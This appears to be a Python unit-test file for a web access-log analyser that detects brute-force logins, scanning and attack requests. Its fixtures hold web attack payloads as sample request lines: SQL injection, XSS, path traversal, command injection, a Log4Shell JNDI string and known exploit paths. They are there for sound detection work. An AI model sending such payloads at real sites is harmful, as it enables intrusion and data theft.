import contextlib
import gzip
import io
import json
import tempfile
import unittest
from pathlib import Path

from famw import weblog
from famw.cli import main

SAMPLE = Path(__file__).resolve().parent.parent / "samples" / "logs" / "access.log"
BROWSER = "Mozilla/5.0 (X11; Linux x86_64; rv:144.0) Gecko/20100101 Firefox/144.0"


def log_line(ip="198.51.100.5", request="GET / HTTP/1.1", status=200, time="24/Nov/2026:10:00:00 +0000", agent=BROWSER, referer="-"):
    return f'{ip} - - [{time}] "{request}" {status} 512 "{referer}" "{agent}"'


def at(second, minute=0):
    return f"24/Nov/2026:10:{minute:02d}:{second:02d} +0000"


def categories(report, ip):
    for client in report.attackers:
        if client.ip == ip:
            return {finding.category: finding for finding in client.findings}
    return {}


class ParsingTests(unittest.TestCase):
    def test_combined_format(self):
        entry = weblog.parse_line(log_line(request="POST /login?next=/home HTTP/2.0", status=302))
        self.assertEqual((entry.ip, entry.method, entry.path, entry.status), ("198.51.100.5", "POST", "/login", 302))
        self.assertEqual(entry.agent, BROWSER)
        self.assertEqual(entry.time.hour, 10)

    def test_common_format_without_agent_and_referer(self):
        entry = weblog.parse_line('192.0.2.1 - bob [24/Nov/2026:10:00:00 +0530] "GET /a HTTP/1.0" 200 12')
        self.assertEqual((entry.method, entry.target, entry.agent), ("GET", "/a", ""))
        self.assertEqual(entry.time.utcoffset().total_seconds(), 5.5 * 3600)

    def test_python_http_server_format(self):
        entry = weblog.parse_line('127.0.0.1 - - [27/Nov/2026 22:48:34] "GET /.env HTTP/1.1" 404 -')
        self.assertEqual((entry.path, entry.status, entry.time.minute), ("/.env", 404, 48))

    def test_apache_format_with_the_site_name_in_front(self):
        entry = weblog.parse_line("www.shop.example:443 " + log_line(ip="203.0.113.9", request="GET /.env HTTP/1.1", status=404))
        self.assertEqual((entry.ip, entry.path, entry.status, entry.agent), ("203.0.113.9", "/.env", 404, BROWSER))

    def test_lines_a_real_apache_wrote_in_vhost_combined(self):
        # Copied from the log of Apache 2.4.67 with two virtual hosts and Debian's
        # vhost_combined definition. The port is the site's own, not the one listened on.
        written = [
            'shop.localhost:80 127.0.0.1 - - [28/Nov/2026:20:41:59 -0800] "GET / HTTP/1.1" 200 228 "-" "curl/8.7.1"',
            'blog.localhost:80 ::1 - - [28/Nov/2026:20:42:14 -0800] "POST /wp-login.php HTTP/1.1" 200 207 "-" '
            '"Mozilla/5.0 (X11; Linux x86_64)"',
            'shop.localhost:80 127.0.0.1 - - [28/Nov/2026:20:42:14 -0800] "GET /search?q=<script>alert(1)</script> HTTP/1.1" '
            '404 395 "-" "evil \\"quoted\\" agent \\\\ back"',
            'shop.localhost:80 127.0.0.1 - - [28/Nov/2026:20:42:14 -0800] "GARBAGE" 400 446 "-" "-"',
            'shop.localhost:80 127.0.0.1 - - [28/Nov/2026:20:42:14 -0800] "GET /a b" 400 446 "-" "-"',
        ]
        read = [weblog.parse_line(line) for line in written]
        self.assertEqual(
            [(entry.ip, entry.method, entry.target, entry.status) for entry in read],
            [
                ("127.0.0.1", "GET", "/", 200),
                ("::1", "POST", "/wp-login.php", 200),
                ("127.0.0.1", "GET", "/search?q=<script>alert(1)</script>", 404),
                ("127.0.0.1", "", "GARBAGE", 400),
                ("127.0.0.1", "", "GET /a b", 400),
            ],
        )
        self.assertEqual(read[0].agent, "curl/8.7.1")
        self.assertEqual(read[2].agent, 'evil \\"quoted\\" agent \\\\ back')
        self.assertEqual(read[0].time.utcoffset().total_seconds(), -8 * 3600)

    def test_ipv6_client_addresses(self):
        for address in ("2001:db8::1", "2001:db8:85a3::8a2e:370:7334", "::1"):
            entry = weblog.parse_line(log_line(ip=address))
            self.assertEqual((entry.ip, entry.status), (address, 200))

    def test_extra_fields_after_the_browser_string_are_ignored(self):
        entry = weblog.parse_line(log_line(request="GET /a HTTP/1.1") + ' "203.0.113.77" 0.004 upstream=10.0.0.5:8080')
        self.assertEqual((entry.target, entry.agent), ("/a", BROWSER))

    def test_request_naming_the_whole_address_as_a_proxy_would(self):
        entry = weblog.parse_line(log_line(request="GET http://www.shop.example/uploads/x.php?a=1 HTTP/1.1", status=404))
        self.assertEqual((entry.method, entry.path), ("GET", "/uploads/x.php"))

    def test_request_that_is_not_http_is_kept_as_raw_text(self):
        entry = weblog.parse_line(log_line(request="\\x16\\x03\\x01", status=400))
        self.assertEqual((entry.method, entry.target), ("", "\\x16\\x03\\x01"))

    def test_escaped_quote_inside_the_request(self):
        entry = weblog.parse_line(log_line(request='GET /?q=\\"x\\" HTTP/1.1'))
        self.assertEqual(entry.status, 200)

    def test_broken_lines_are_counted_not_fatal(self):
        report = weblog.analyze(["complete rubbish", "", log_line()])
        self.assertEqual((report.lines, report.unreadable_lines, report.requests), (2, 1, 1))


class ClassifyTests(unittest.TestCase):
    def found(self, target, **kwargs):
        return set(weblog.classify(weblog.parse_line(log_line(request=f"GET {target} HTTP/1.1", **kwargs))))

    def test_attack_payloads(self):
        cases = {
            "/p?id=1%27%20UNION%20SELECT%20user,pass%20FROM%20users--": "sql-injection",
            "/p?id=1+OR+1=1": "sql-injection",
            "/p?id=1%2527%2520OR%2520%25271%2527%253D%25271": "sql-injection",
            "/p?id=1;WAITFOR%20DELAY%20'0:0:5'": "sql-injection",
            "/s?q=<script>alert(1)</script>": "xss",
            "/s?q=%3Csvg%20onload%3Dalert(1)%3E": "xss",
            "/s?next=javascript:alert(1)": "xss",
            "/d?f=..%2f..%2f..%2fetc%2fpasswd": "path-traversal",
            "/d?f=....//....//windows/win.ini": "path-traversal",
            "/d?f=php://filter/convert.base64-encode/resource=index": "path-traversal",
            "/ping?h=1.1.1.1;cat+/etc/hostname": "command-injection",
            "/ping?h=$(whoami)": "command-injection",
            "/d?f=file:///etc/hostname": "path-traversal",
            "/d?f=file://localhost/c:/users": "path-traversal",
            "/cgi-bin/.%2e/.%2e/bin/sh": "known-exploit",
            # These four were seen in a real log (see the README) and were not recognised at first.
            "/uploads/dede/sys_verifies.php?action=getfiles&refiles%5B0%5D=123": "known-exploit",
            "/static/common/user/uedit/php/controller.php?action=catchimage": "known-exploit",
            "/index.php?option=com_sppagebuilder&task=asset.uploadCustomIcon": "known-exploit",
            "/admin/fckeditor/editor/filemanager/browser/default/browser.html": "known-exploit",
            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php": "known-exploit",
            "/.env": "sensitive-file",
            "/.git/HEAD": "sensitive-file",
            "/site/backup.sql": "sensitive-file",
        }
        for target, category in cases.items():
            with self.subTest(target=target):
                self.assertIn(category, self.found(target))

    def test_ordinary_requests_are_not_flagged(self):
        for target in (
            "/",
            "/search?q=select+a+gift+from+our+range",
            "/search?q=rock+and+roll",
            "/items?a=1;id=2",
            "/items?sort=price&id=7",
            "/blog/how-to-script-your-backups",
            "/docs/union-membership",
            "/environment",
            "/files/report.final.pdf",
            "/confirm-email?token=abc",
            "/api/onload-settings",
            # A crawler following a broken link, seen in a real Apache log.
            "/misc/nmh//%22file://$file/%22",
            "/docs/profile://settings",
            "/help/editor/filemanager-guide",
        ):
            with self.subTest(target=target):
                self.assertEqual(self.found(target), set())

    def test_attack_carried_in_a_header(self):
        entry = weblog.parse_line(log_line(agent="${jndi:ldap://192.0.2.1/a}"))
        self.assertEqual(weblog.classify(entry), {"known-exploit": "browser string"})
        entry = weblog.parse_line(log_line(referer="https://x.example/?q=' OR '1'='1"))
        self.assertEqual(weblog.classify(entry), {"sql-injection": "referring page"})


class BruteForceTests(unittest.TestCase):
    def attempts(self, count, status=200, gap=2, ip="203.0.113.9", path="/login"):
        return [
            log_line(ip=ip, request=f"POST {path} HTTP/1.1", status=status, time=at((n * gap) % 60, (n * gap) // 60))
            for n in range(count)
        ]

    def test_many_login_posts_in_a_short_time(self):
        report = weblog.analyze(self.attempts(30))
        finding = categories(report, "203.0.113.9")["brute-force"]
        self.assertEqual((finding.severity, finding.count), ("high", 30))
        self.assertFalse(any("possible successful login" in note for note in finding.notes))

    def test_a_few_mistyped_passwords_are_not_an_attack(self):
        report = weblog.analyze(self.attempts(4) + [log_line(ip="203.0.113.9", request="POST /login HTTP/1.1", status=302)])
        self.assertEqual(report.attackers, [])

    def test_slow_attempts_spread_over_hours_stay_under_the_window(self):
        lines = [
            log_line(ip="203.0.113.9", request="POST /login HTTP/1.1", time=f"24/Nov/2026:{hour:02d}:00:00 +0000")
            for hour in range(24)
        ]
        self.assertEqual(weblog.analyze(lines).attackers, [])
        self.assertEqual(len(weblog.analyze(lines, options=weblog.Options(window_minutes=24 * 60)).attackers), 1)

    def test_changed_answer_after_many_failures_is_called_out(self):
        lines = self.attempts(25) + [
            log_line(ip="203.0.113.9", request="POST /login HTTP/1.1", status=302, time=at(0, 5))
        ]
        finding = categories(weblog.analyze(lines), "203.0.113.9")["brute-force"]
        self.assertTrue(any("possible successful login: answer changed to 302" in note for note in finding.notes))

    def test_basic_auth_failures_count_on_any_address(self):
        lines = [
            log_line(ip="203.0.113.9", request="GET /admin/ HTTP/1.1", status=401, time=at(n)) for n in range(15)
        ]
        self.assertIn("brute-force", categories(weblog.analyze(lines), "203.0.113.9"))

    def test_threshold_is_adjustable(self):
        lines = self.attempts(6)
        self.assertEqual(weblog.analyze(lines).attackers, [])
        self.assertEqual(len(weblog.analyze(lines, options=weblog.Options(login_threshold=5)).attackers), 1)


class ScanningTests(unittest.TestCase):
    def test_scanner_named_in_the_browser_string(self):
        report = weblog.analyze([log_line(ip="203.0.113.3", agent="Mozilla/5.0 (compatible; Nmap Scripting Engine)")])
        self.assertIn("scanner-tool", categories(report, "203.0.113.3"))

    def test_many_different_missing_addresses(self):
        lines = [log_line(ip="203.0.113.3", request=f"GET /guess{n} HTTP/1.1", status=404) for n in range(25)]
        self.assertEqual(categories(weblog.analyze(lines), "203.0.113.3")["path-scan"].count, 25)

    def test_one_broken_link_hit_repeatedly_is_not_scanning(self):
        lines = [log_line(ip="198.51.100.8", request="GET /favicon.ico HTTP/1.1", status=404) for _ in range(200)]
        self.assertEqual(weblog.analyze(lines).attackers, [])

    def test_exposed_file_is_high_and_named(self):
        lines = [
            log_line(ip="203.0.113.3", request="GET /.env HTTP/1.1", status=404),
            log_line(ip="203.0.113.3", request="GET /.git/config HTTP/1.1", status=200),
        ]
        finding = categories(weblog.analyze(lines), "203.0.113.3")["sensitive-file"]
        self.assertEqual(finding.severity, "high")
        self.assertTrue(any("/.git/config" in note for note in finding.notes))
        blocked = weblog.analyze(lines[:1])
        self.assertEqual(categories(blocked, "203.0.113.3")["sensitive-file"].severity, "low")


class SampleLogTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.report = weblog.analyze(weblog.read_files([str(SAMPLE)]), sources=[str(SAMPLE)])

    def test_exactly_the_five_planted_attackers_are_reported(self):
        self.assertEqual(
            {client.ip for client in self.report.attackers},
            {"203.0.113.9", "203.0.113.77", "203.0.113.140", "203.0.113.201", "192.0.2.66"},
        )
        self.assertEqual(self.report.clients, 66)
        self.assertEqual(self.report.unreadable_lines, 1)

    def test_each_attacker_is_recognised_for_what_it_did(self):
        self.assertEqual(set(categories(self.report, "203.0.113.9")), {"brute-force"})
        self.assertEqual(set(categories(self.report, "203.0.113.77")), {"sql-injection", "scanner-tool"})
        self.assertEqual(set(categories(self.report, "203.0.113.140")), {"sensitive-file", "path-scan"})
        self.assertEqual(
            set(categories(self.report, "203.0.113.201")), {"xss", "path-traversal", "command-injection"}
        )
        self.assertIn("known-exploit", categories(self.report, "192.0.2.66"))

    def test_examples_do_not_repeat_the_same_request(self):
        examples = categories(self.report, "203.0.113.77")["sql-injection"].examples
        self.assertEqual(len(examples), len({example.split("] ", 1)[1] for example in examples}))


class CommandLineTests(unittest.TestCase):
    def run_cli(self, *argv):
        out = io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
            code = main(list(argv))
        return code, out.getvalue()

    def test_text_report_and_exit_code(self):
        code, text = self.run_cli("logs", str(SAMPLE))
        self.assertEqual(code, 1)
        self.assertIn("Addresses with attack activity: 5", text)
        self.assertIn("possible successful login", text)

    def test_json_and_gzip_input(self):
        with tempfile.TemporaryDirectory() as folder:
            packed = Path(folder) / "access.log.gz"
            with gzip.open(packed, "wt", encoding="utf-8") as handle:
                handle.write(SAMPLE.read_text(encoding="utf-8"))
            code, text = self.run_cli("logs", "--json", str(packed))
        data = json.loads(text)
        self.assertEqual(code, 1)
        self.assertEqual(len(data["attackers"]), 5)
        self.assertEqual(data["attackers"][0]["findings"][0]["title"], "SQL injection")

    def test_clean_log_exits_zero(self):
        with tempfile.TemporaryDirectory() as folder:
            clean = Path(folder) / "clean.log"
            clean.write_text(log_line() + "\n", encoding="utf-8")
            code, text = self.run_cli("logs", str(clean))
        self.assertEqual(code, 0)
        self.assertIn("No attacks recognised.", text)

    def test_file_with_no_log_lines_is_an_error(self):
        with tempfile.TemporaryDirectory() as folder:
            other = Path(folder) / "notes.txt"
            other.write_text("this is not a log\n", encoding="utf-8")
            code, _ = self.run_cli("logs", str(other))
        self.assertEqual(code, 2)


if __name__ == "__main__":
    unittest.main()
